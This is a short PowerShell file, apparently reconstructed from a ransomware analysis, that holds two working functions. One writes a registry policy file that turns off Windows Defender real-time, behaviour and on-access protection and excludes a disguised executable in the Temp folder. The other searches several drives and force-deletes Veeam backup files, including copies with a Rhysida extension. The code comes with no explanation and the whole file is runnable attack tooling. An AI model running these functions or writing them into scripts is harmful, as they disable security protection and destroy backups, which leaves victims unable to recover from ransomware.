# Reconstruction of the two displayed PowerShell fragments; not original malware.
function Write-DefenderPolicy {
param($polPath)
$entries = @(
 @('SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection','DisableRealtimeMonitoring',1),
 @('SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection','DisableBehaviorMonitoring',1),
 @('SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection','DisableScanOnRealtimeEnable',1),
 @('SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection','DisableOnAccessProtection',1),
 @('SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths','C:\Windows\Temp\wupdsvc.exe',0)
)
$ms = New-Object IO.MemoryStream
$bw = New-Object IO.BinaryWriter($ms)
$bw.Write([Text.Encoding]::ASCII.GetBytes('PReg'))
$bw.Write([uint32]1)
function U($s){ return [Text.Encoding]::Unicode.GetBytes($s) }
foreach($e in $entries){
 $bw.Write((U '[')); $bw.Write((U $e[0])); $bw.Write([uint16]0); $bw.Write((U ';'))
 $bw.Write((U $e[1])); $bw.Write([uint16]0); $bw.Write((U ';'))
 $bw.Write([uint32]4); $bw.Write((U ';'))
 $bw.Write([uint32]4); $bw.Write((U ';'))
 $bw.Write([uint32]$e[2]); $bw.Write((U ']'))
}
$bw.Flush()
[IO.File]::WriteAllBytes($polPath,$ms.ToArray())
}
function Delete-VeeamBackups {
$log = 'C:\Windows\Temp\vdel.log'
Set-Content -Path $log -Value ('START ' + (Get-Date -Format s))
$files = Get-ChildItem -Path 'F:\','G:\','E:\','C:\' -Recurse -File -Include *.vbk,*.vib,*.vrb,*.vbm,*.vbk.rhysida,*.vib.rhysida,*.vrb.rhysida,*.vbm.rhysida -ErrorAction SilentlyContinue |
 Sort-Object LastWriteTime -Descending
Add-Content $log ('FOUND ' + $files.Count)
$i = 0
foreach ($f in $files) {
 try {
  Remove-Item -LiteralPath $f.FullName -Force -ErrorAction Stop
  $i++
  if ($i % 20 -eq 0) { Add-Content $log ('DEL ' + $i + ' ' + $f.FullName) }
 } catch { Add-Content $log ('ERR ' + $f.FullName + ' :: ' + $_.Exception.Message) }
}
Add-Content $log ('DONE ' + $i)
}
